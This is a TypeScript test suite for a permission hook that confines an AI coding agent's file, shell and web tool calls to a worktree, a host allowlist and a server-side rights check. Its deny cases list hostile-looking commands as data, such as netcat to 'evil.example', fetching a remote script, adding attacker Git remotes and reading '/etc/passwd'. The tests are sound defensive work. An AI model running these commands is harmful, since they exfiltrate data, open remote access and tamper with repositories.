// The permission hook refuses what the profile forbids (security.md T6, T7, T13; governance.md "Rights": a factory run has
// no prompt, so every doubt is a denial). The decision is a pure function of the profile and the call, so it is tested
// directly; the hook program is also started once as a real process with a profile file and a call on stdin.
import assert from "node:assert/strict";
import { spawnHidden as spawn } from "../process-hygiene/hidden-process.ts";
import * as fs from "node:fs/promises";
import * as path from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

import type { Right, RunRole } from "../adapters/api.ts";
import { decide, isInside, parseCommand } from "../adapters/claude/permission.ts";
import { parseProfile, runHook } from "../adapters/claude/permission-hook.ts";
import { buildProfile, type ClaudeProfile } from "../adapters/claude/profile.ts";
import { disposeScratch, makeScratch } from "./scratch.ts";

interface Place {
	readonly root: string;
	readonly worktree: string;
	readonly taskDir: string;
	readonly executions: string;
	readonly outside: string;
}

const withPlace = async (run: (place: Place) => Promise<void>): Promise<void> => {
	const owned = await makeScratch("claude-hook-");
	const root = owned.path;
	try {
		const place: Place = { root, worktree: path.join(root, "wt"), taskDir: path.join(root, "executions", "exec-1", "claude"), executions: path.join(root, "executions"), outside: path.join(root, "outside") };
		await Promise.all([fs.mkdir(place.worktree, { recursive: true }), fs.mkdir(place.taskDir, { recursive: true }), fs.mkdir(place.outside, { recursive: true })]);
		await run(place);
	} finally {
		await disposeScratch(owned);
	}
};

const tool = (target: string, conditions: Record<string, unknown> | null = null): Right => ({ action: "tool", target, conditions });

const profileOf = (place: Place, role: RunRole, rights: readonly Right[], extraNetworkHosts: string[] = []): ClaudeProfile =>
	buildProfile({ role, rights, worktreePath: place.worktree, taskDir: place.taskDir, protectedText: [place.executions, path.join(place.root, "home", ".claude")], extraNetworkHosts }).profile;

const implementer = (place: Place): ClaudeProfile => profileOf(place, "implement", [tool("Edit"), tool("Write"), tool("Bash", { commands: ["npm test", "git status", "git add", "git commit"] })]);
const wideShell = (place: Place): ClaudeProfile => profileOf(place, "implement", [tool("Edit"), tool("Write"), tool("Bash"), tool("WebFetch")]);

const call = (place: Place, name: string, input: Record<string, unknown>) => ({ tool_name: name, tool_input: input, cwd: place.worktree });
const bash = (place: Place, command: string) => call(place, "Bash", { command });

const verdict = (profile: ClaudeProfile, input: ReturnType<typeof call>): string => decide(profile, input).decision;

test("file tools: reading is confined to the worktree and the task folder, writing to the worktree", async () => {
	await withPlace(async (place) => {
		const profile = implementer(place);
		assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(place.worktree, "src", "a.ts") })), "allow");
		assert.equal(verdict(profile, call(place, "Read", { file_path: "src/a.ts" })), "allow", "a relative path is the worktree's");
		assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(place.taskDir, "task.md") })), "allow");
		assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(place.outside, "secret.txt") })), "deny");
		assert.equal(verdict(profile, call(place, "Read", {})), "deny", "a read that names no path cannot be checked");
		assert.equal(verdict(profile, call(place, "Grep", { pattern: "x" })), "allow", "a search with no folder searches the worktree");
		assert.equal(verdict(profile, call(place, "Grep", { pattern: "x", path: place.outside })), "deny");
		assert.equal(verdict(profile, call(place, "Edit", { file_path: path.join(place.worktree, "a.ts") })), "allow");
		assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(place.taskDir, "task.md") })), "deny", "the task folder is read only");
		assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(place.outside, "x") })), "deny");
	});
});

test("path escape: a `..` path and a link out of the worktree are refused (path-escape)", async () => {
	await withPlace(async (place) => {
		const profile = implementer(place);
		assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(place.worktree, "..", "outside", "x.txt") })), "deny");
		assert.equal(verdict(profile, call(place, "Edit", { file_path: "../outside/x.txt" })), "deny");
		const link = path.join(place.worktree, "link");
		await fs.symlink(place.outside, link, "junction");
		assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(link, "x.txt") })), "deny", "a junction to another folder is its target");
		assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(link, "x.txt") })), "deny");
		assert.ok(isInside(place.worktree, path.join(place.worktree, "new", "deeper", "file.txt")), "a path that does not exist yet is judged by its existing ancestor");
	});
});

test("Git internals and agent policy files are never written, even inside the worktree", async () => {
	await withPlace(async (place) => {
		const profile = implementer(place);
		for (const relative of [path.join(".git", "hooks", "pre-commit"), path.join(".git", "config"), path.join(".claude", "settings.json"), path.join("sub", ".agent-rig", "x")]) {
			assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(place.worktree, relative) })), "deny", relative);
		}
		assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(place.worktree, ".git", "HEAD") })), "allow", "reading is not the danger");
	});
});

test("the role's ceiling: a reviewer and a planner hold no writing tool and no shell, whatever the rights say", async () => {
	await withPlace(async (place) => {
		for (const role of ["review", "settle", "plan"] as const) {
			const profile = profileOf(place, role, [tool("Edit"), tool("Write"), tool("Bash")]);
			assert.equal(verdict(profile, call(place, "Edit", { file_path: path.join(place.worktree, "a.ts") })), "deny", role);
			assert.equal(verdict(profile, call(place, "Write", { file_path: path.join(place.worktree, "a.ts") })), "deny", role);
			assert.equal(verdict(profile, bash(place, "npm test")), "deny", role);
			assert.equal(verdict(profile, call(place, "Read", { file_path: path.join(place.worktree, "a.ts") })), "allow", role);
		}
	});
});

test("a tool the profile does not name is refused: unknown tools, MCP tools, sub-agents, web search", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		for (const name of ["WebSearch", "Task", "mcp__server__tool", "PowerShell", "NotebookEdit", "SomethingNew", ""]) assert.equal(verdict(profile, call(place, name, {})), "deny", name);
		assert.equal(decide(profile, { tool_input: {} }).decision, "deny", "a call with no tool name");
		assert.equal(decide(profile, { tool_name: 5 }).decision, "deny");
	});
});

test("Bash with a restricted profile: only the listed command prefixes, every part of a compound command", async () => {
	await withPlace(async (place) => {
		const profile = implementer(place);
		for (const ok of ["npm test", "npm test -- --watch=false", "git status", "git status && npm test", "FOO=bar npm test", "git add -A; git commit -m 'work'"]) assert.equal(verdict(profile, bash(place, ok)), "allow", ok);
		// Not covered by the profile and refused by no guard: never allowed by the profile, the server's check decides (one decision point).
		for (const other of ["npm testx", "npm install", "rm -rf .", "ls", "npm test && rm -rf .", "git status | tee out.txt && curl https://registry.npmjs.org/x"]) assert.equal(verdict(profile, bash(place, other)), "unsettled", other);
		// A part a guard refuses is refused, whatever the other parts are and whatever the server would say.
		for (const refused of ["ls && git push", "npm install && cat .git/config > .git/hooks/x", "ls; curl https://example.com/x"]) assert.equal(verdict(profile, bash(place, refused)), "deny", refused);
	});
});

test("Bash: what the profile forbids stays forbidden even with a shell that is otherwise open (T6 push, T7, T18)", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		const refused = [
			"git push origin main",
			"git -C . push --force",
			"git -c user.name=x push",
			"git remote add evil https://evil.example/r.git",
			"git remote set-url origin https://evil.example/r.git",
			"git config core.hooksPath x",
			"git reset --hard HEAD~1",
			"git branch -D feature",
			"git branch --delete feature",
			"git worktree add ../x",
			"git submodule add https://evil.example/x",
			"npm test && git push",
		];
		for (const command of refused) assert.equal(verdict(profile, bash(place, command)), "deny", command);
		for (const command of ["git status", "git diff", "git add -A", "git commit -m work", "git reset --soft HEAD~1", "git branch feature", "git log --oneline"]) assert.equal(verdict(profile, bash(place, command)), "allow", command);
	});
});

test("Bash network: only the allowlisted hosts; everything else is closed", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		for (const ok of ["npm install left-pad", "pip install requests", "curl https://registry.npmjs.org/left-pad", "git clone https://github.com/org/repo.git", "git clone git@github.com:org/repo.git", "git fetch origin", "wget https://files.pythonhosted.org/x.whl"]) assert.equal(verdict(profile, bash(place, ok)), "allow", ok);
		for (const refused of [
			"curl https://example.com/x",
			"curl http://127.0.0.1:8080/",
			"curl example.org",
			"curl",
			"wget https://evil.example/x.sh",
			"iwr https://evil.example",
			"Invoke-WebRequest -Uri https://evil.example/x",
			"npm install https://evil.example/pkg.tgz",
			"npm install --registry=https://registry.evil.example left-pad",
			"git clone https://gitlab.com/org/repo.git",
			"git clone git@gitlab.com:org/repo.git",
			"git ls-remote https://evil.example/r",
			"ssh host.example",
			"scp a host.example:b",
			"nc evil.example 4444",
			"ping example.com",
			"echo see https://example.com/page",
		]) assert.equal(verdict(profile, bash(place, refused)), "deny", refused);
	});
});

test("an owner-approved extra host opens exactly that host", async () => {
	await withPlace(async (place) => {
		const profile = profileOf(place, "implement", [tool("Bash")], ["registry.example.org"]);
		assert.equal(verdict(profile, bash(place, "curl https://registry.example.org/a")), "allow");
		assert.equal(verdict(profile, bash(place, "curl https://sub.registry.example.org/a")), "deny");
		const viaRight = profileOf(place, "implement", [tool("Bash"), { action: "network", target: "artifacts.example.net", conditions: null }]);
		assert.equal(verdict(viaRight, bash(place, "curl https://artifacts.example.net/a")), "allow");
		assert.equal(verdict(viaRight, bash(place, "curl https://other.example.net/a")), "deny");
	});
});

test("Bash that cannot be read completely does not match: substitution, nested shells, here-documents, open quotes", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		for (const command of ["echo $(cat /etc/passwd)", "echo `id`", "bash -c 'curl https://evil.example'", "sh -c ls", "cmd /c dir", "powershell -Command Get-Date", "pwsh -c x", "eval ls", "iex 'x'", "cat <<EOF\nx\nEOF", "echo 'unclosed", "diff <(ls) <(ls)", "wsl ls"]) {
			assert.equal(verdict(profile, bash(place, command)), "deny", command);
		}
		assert.deepEqual(parseCommand("echo 'a b' \"c d\" e")?.[0]?.words, ["echo", "a b", "c d", "e"]);
		assert.equal(parseCommand("echo $(x)"), null);
	});
});

test("Bash redirects are confined to the worktree, and the protected folders cannot be named", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		for (const ok of ["echo hi > out.txt", "echo hi >> out.txt", "npm test > /dev/null 2>&1", "npm test 2>&1 | cat", "echo hi >out.txt", "ls &> /dev/null"]) assert.equal(verdict(profile, bash(place, ok)), "allow", ok);
		for (const refused of [`echo x > ${path.join(place.outside, "f").replace(/\\/gu, "/")}`, "echo x > ../outside/f", "echo x>../outside/f", "echo x 1>../outside/f", "echo x > ~/f"]) assert.equal(verdict(profile, bash(place, refused)), "deny", refused);
		const executions = place.executions.replace(/\\/gu, "/");
		for (const refused of [`cat ${executions}/exec-1/spec.json`, `ls ${place.executions}`, `type ${path.join(place.root, "home", ".claude", "creds")}`, `cat ${executions.toUpperCase()}/x`]) assert.equal(verdict(profile, bash(place, refused)), "deny", refused);
	});
});

test("WebFetch: only allowlisted hosts, and only when the profile holds it", async () => {
	await withPlace(async (place) => {
		const profile = wideShell(place);
		assert.equal(verdict(profile, call(place, "WebFetch", { url: "https://github.com/org/repo" })), "allow");
		assert.equal(verdict(profile, call(place, "WebFetch", { url: "https://example.com/" })), "deny");
		assert.equal(verdict(profile, call(place, "WebFetch", { url: "not a url" })), "deny");
		assert.equal(verdict(profile, call(place, "WebFetch", {})), "deny");
		assert.equal(verdict(implementer(place), call(place, "WebFetch", { url: "https://github.com/org/repo" })), "unsettled", "not in this profile: the server's check decides");
		assert.equal(verdict(implementer(place), call(place, "WebFetch", { url: "https://example.com/" })), "deny", "off the allowlist whatever the server says");
	});
});

test("buildProfile: rights become tool rules; what cannot be expressed or is above the ceiling is dropped with a reason", async () => {
	await withPlace(async (place) => {
		const built = buildProfile({
			role: "implement",
			rights: [tool("Edit"), tool("Bash", { commands: ["npm test", "git status"] }), { action: "bash", target: "node scripts/check.js", conditions: null }, tool("Bash", { commands: ["rm -rf; curl x"] }), { action: "push", target: "origin", conditions: null }, { action: "network", target: "not a host", conditions: null }, tool("Teleport")],
			worktreePath: place.worktree,
			taskDir: place.taskDir,
			protectedText: [],
		});
		assert.deepEqual([...built.profile.allowedTools], ["Read", "Glob", "Grep", "Edit", "Bash(npm test:*)", "Bash(git status:*)", "Bash(node scripts/check.js:*)"]);
		assert.deepEqual(built.dropped.map((entry) => entry.reason), ["command prefix has characters a rule cannot carry", "not expressible as a Claude tool rule", "network target is not a host name", "Teleport is above the ceiling of the role"]);
		assert.deepEqual(built.profile.writeDirs, [place.worktree]);
		assert.equal(built.profile.rights.length, 3);
		const open = buildProfile({ role: "implement", rights: [tool("Bash", { commands: ["npm test"] }), tool("Bash")], worktreePath: place.worktree, taskDir: place.taskDir, protectedText: [] });
		assert.ok(open.profile.allowedTools.includes("Bash") && !open.profile.allowedTools.some((rule) => rule.startsWith("Bash(")), "a bare Bash covers its prefixes");
	});
});

// A right is never expressed wider than what it says (governance.md "The width of a grant"): a grant of the chief engineer is the request's own
// call, `{ tool_input }`, and an exact or command grant reaches the profile in that form. A Claude rule cannot name exactly one call (the whole
// input), nor the allowlist of a command width, so such a right is dropped with its reason and stays with the permission hook; it never becomes
// a rule for the whole tool. The same holds for any condition the profile does not read.
test("buildProfile: a call, or a right with a condition no Claude rule carries, is dropped, never widened into the whole tool", async () => {
	await withPlace(async (place) => {
		const calls: Right[] = [
			tool("Bash", { tool_input: { command: "git status" } }),
			tool("Bash", { tool_input: { command: "npm test -- --grep probe" } }),
			tool("Edit", { tool_input: { file_path: "src/a.ts", old_string: "a", new_string: "b" } }),
			tool("WebFetch", { tool_input: { url: "https://github.com/org/repo" } }),
			tool("Edit", { path: "docs" }),
			tool("Bash", { commands: ["git status"], cwd: "/" }),
			{ action: "bash", target: "npm test", conditions: { tool_input: { command: "npm test" } } },
			{ action: "network", target: "github.com", conditions: { port: 22 } },
		];
		const built = buildProfile({ role: "implement", rights: calls, worktreePath: place.worktree, taskDir: place.taskDir, protectedText: [] });
		assert.deepEqual([...built.profile.allowedTools], ["Read", "Glob", "Grep"], "no rule for any of them");
		assert.deepEqual(built.profile.rights, []);
		assert.deepEqual(built.dropped.map((entry) => entry.right), calls);
		assert.ok(built.dropped.slice(0, 4).every((entry) => /one call/u.test(entry.reason)), built.dropped.map((entry) => entry.reason).join("; "));
		const baseline = buildProfile({ role: "implement", rights: [], worktreePath: place.worktree, taskDir: place.taskDir, protectedText: [] }).profile;
		assert.deepEqual(built.profile.networkHosts, baseline.networkHosts, "a host right with a condition adds no host");
		const profile = built.profile;
		// Never allowed by the profile: the server's check decides each call by the grant's width (one decision point).
		for (const command of ["git status", "rm -rf build", "git status --short"]) assert.equal(verdict(profile, bash(place, command)), "unsettled", command); // removal-guard: data-only
		assert.equal(verdict(profile, call(place, "Edit", { file_path: "src/a.ts", old_string: "a", new_string: "b" })), "unsettled");
		assert.equal(verdict(profile, call(place, "Edit", { file_path: ".git/config", old_string: "a", new_string: "b" })), "deny", "a guard is never asked");
		// The plain rights beside them are expressed as before.
		const mixed = buildProfile({ role: "implement", rights: [...calls, tool("Edit"), tool("Bash", { commands: ["git status"] })], worktreePath: place.worktree, taskDir: place.taskDir, protectedText: [] });
		assert.deepEqual([...mixed.profile.allowedTools], ["Read", "Glob", "Grep", "Edit", "Bash(git status:*)"]);
	});
});

test("the hook program: an unreadable profile, an unreadable call or a crash is a denial; an allowed call exits zero", async () => {
	await withPlace(async (place) => {
		const profile = implementer(place);
		const text = JSON.stringify(profile);
		const ok = await runHook(JSON.stringify(call(place, "Read", { file_path: "a.ts" })), text);
		assert.equal(ok.exitCode, 0);
		assert.equal((JSON.parse(ok.stdout) as { hookSpecificOutput: { permissionDecision: string } }).hookSpecificOutput.permissionDecision, "allow");
		const no = await runHook(JSON.stringify(bash(place, "git push")), text);
		assert.equal(no.exitCode, 2);
		assert.equal((JSON.parse(no.stdout) as { hookSpecificOutput: { permissionDecision: string } }).hookSpecificOutput.permissionDecision, "deny");
		assert.ok(no.stderr.length > 0, "Claude Code shows stderr to the agent when a call is blocked");
		for (const [stdin, profileText] of [[JSON.stringify(call(place, "Read", { file_path: "a.ts" })), null], [JSON.stringify(call(place, "Read", { file_path: "a.ts" })), "{ not json"], [JSON.stringify(call(place, "Read", { file_path: "a.ts" })), JSON.stringify({ ...profile, version: 2 })], ["garbage", text], ["[1]", text], ["", text]] as const) {
			const result = await runHook(stdin, profileText);
			assert.equal(result.exitCode, 2, `${stdin} / ${profileText}`);
			assert.equal((JSON.parse(result.stdout) as { hookSpecificOutput: { permissionDecision: string } }).hookSpecificOutput.permissionDecision, "deny");
		}
		assert.equal(parseProfile(text)?.role, "implement");
		assert.equal(parseProfile("{}"), null);
	});
});

// One decision point (governance.md "Rights"): a call the profile does not settle goes to the server's check of the run, with the run's own
// registry file; without it, or with any answer that is not a clear "allowed", it is denied (a factory run has no prompt).
test("the hook program: a call the profile does not settle is asked of the server, and every doubt is a denial", async () => {
	await withPlace(async (place) => {
		const text = JSON.stringify(implementer(place));
		const stdin = JSON.stringify(bash(place, "ls src"));
		const decisionOf = (outcome: { stdout: string }) => (JSON.parse(outcome.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } }).hookSpecificOutput;
		const noWay = await runHook(stdin, text);
		assert.equal(noWay.exitCode, 2);
		assert.match(decisionOf(noWay).permissionDecisionReason, /no way to ask the factory/u);
		for (const registryText of [null, "{", JSON.stringify({ apiUrl: "ftp://x", token: "t", runId: "r" }), JSON.stringify({ apiUrl: "https://f.invalid", token: "", runId: "r" })]) {
			const bad = await runHook(stdin, text, registryText);
			assert.equal(bad.exitCode, 2, String(registryText));
			assert.match(decisionOf(bad).permissionDecisionReason, /registry credential cannot be read/u);
		}
		const registry = JSON.stringify({ apiUrl: "https://factory.invalid/api/", token: "run-token", runId: "run-1" });
		let now = 0;
		const sent: { url: string; auth: string; body: unknown }[] = [];
		const scripted = (answers: Array<{ status: number; body: unknown } | "refused">) => ({
			transport: async (url: string, init: RequestInit) => {
				sent.push({ url, auth: String((init.headers as Record<string, string>).Authorization), body: init.body === undefined ? undefined : JSON.parse(String(init.body)) });
				const next = answers.shift() ?? { status: 200, body: { state: "open" } };
				if (next === "refused") throw new TypeError("fetch failed: ECONNREFUSED");
				return Response.json(next.body, { status: next.status });
			},
			clock: { now: () => now },
			sleep: async (ms: number) => { now += ms; },
		});
		const allowed = await runHook(stdin, text, registry, scripted([{ status: 200, body: { allowed: true, source: "grant", ref: "g" } }]));
		assert.equal(allowed.exitCode, 0);
		assert.equal(sent[0]!.url, "https://factory.invalid/api/rights/check");
		assert.equal(sent[0]!.auth, "Bearer run-token");
		assert.deepEqual(sent[0]!.body, { run_id: "run-1", action: "tool", target: { target: "Bash", conditions: { tool_input: { command: "ls src" } } } });
		const guarded = await runHook(JSON.stringify(bash(place, "git push")), text, registry, scripted([{ status: 200, body: { allowed: true, source: "grant" } }]));
		assert.equal(guarded.exitCode, 2, "a guard is never asked: the server's grant cannot lift it");
		assert.equal(sent.length, 1, "no request was sent for the guarded call");
		const cases: Array<[Array<{ status: number; body: unknown } | "refused">, RegExp]> = [
			[["refused"], /unreachable/u],
			[[{ status: 503, body: {} }], /unavailable/u],
			[[{ status: 403, body: { code: "forbidden" } }], /cannot be read/u],
			[[{ status: 200, body: { allowed: true, source: "owner-said-so" } }], /without a role, record or grant/u],
			[[{ status: 200, body: { allowed: false, source: "refused", reason: "denied" } }], /Refused by the Factory: denied/u],
			[[{ status: 200, body: { allowed: false, source: "none" } }, { status: 202, body: { id: "req-1" } }, { status: 200, body: { state: "call_owner" } }], /handed request req-1 to the owner/u],
			[[{ status: 200, body: { allowed: false, source: "none" } }, { status: 202, body: { id: "req-2" } }], /still waiting \(request req-2\)/u],
		];
		for (const [answers, reason] of cases) {
			now = 0;
			const outcome = await runHook(stdin, text, registry, scripted(answers));
			assert.equal(outcome.exitCode, 2, String(reason));
			assert.match(decisionOf(outcome).permissionDecisionReason, reason);
		}
		assert.ok(now < 60_000, "the wait ends before the hook's own limit");
		now = 0;
		const granted = await runHook(stdin, text, registry, scripted([{ status: 200, body: { allowed: false, source: "none" } }, { status: 202, body: { id: "req-3" } }, { status: 200, body: { state: "open" } }, { status: 200, body: { state: "granted" } }]));
		assert.equal(granted.exitCode, 0);
		assert.match(decisionOf(granted).permissionDecisionReason, /answer to the right request/u);
	});
});

const runProgram = (script: string, args: string[], stdin: string): Promise<{ code: number | null; stdout: string; stderr: string }> =>
	new Promise((resolve, reject) => {
		const child = spawn(process.execPath, [script, ...args], { stdio: ["pipe", "pipe", "pipe"], windowsHide: true });
		let stdout = "";
		let stderr = "";
		child.stdout.on("data", (chunk: Buffer) => {
			stdout += chunk.toString("utf8");
		});
		child.stderr.on("data", (chunk: Buffer) => {
			stderr += chunk.toString("utf8");
		});
		child.on("error", reject);
		child.on("close", (code) => resolve({ code, stdout, stderr }));
		child.stdin.end(stdin);
	});

test("the hook program as a real process: stdin call and profile file in, decision and exit code out", async () => {
	await withPlace(async (place) => {
		const script = fileURLToPath(new URL("../adapters/claude/permission-hook.ts", import.meta.url));
		const profileFile = path.join(place.root, "profile.json");
		await fs.writeFile(profileFile, JSON.stringify(implementer(place)));
		const allowed = await runProgram(script, [profileFile], JSON.stringify(call(place, "Edit", { file_path: path.join(place.worktree, "a.ts") })));
		assert.equal(allowed.code, 0, allowed.stderr);
		assert.match(allowed.stdout, /"permissionDecision":"allow"/u);
		const denied = await runProgram(script, [profileFile], JSON.stringify(call(place, "Edit", { file_path: path.join(place.outside, "a.ts") })));
		assert.equal(denied.code, 2);
		assert.match(denied.stdout, /"permissionDecision":"deny"/u);
		const noProfile = await runProgram(script, [path.join(place.root, "missing.json")], JSON.stringify(call(place, "Read", { file_path: "a.ts" })));
		assert.equal(noProfile.code, 2, "a profile that cannot be read denies everything");
		const noArgument = await runProgram(script, [], "{}");
		assert.equal(noArgument.code, 2);
	});
});
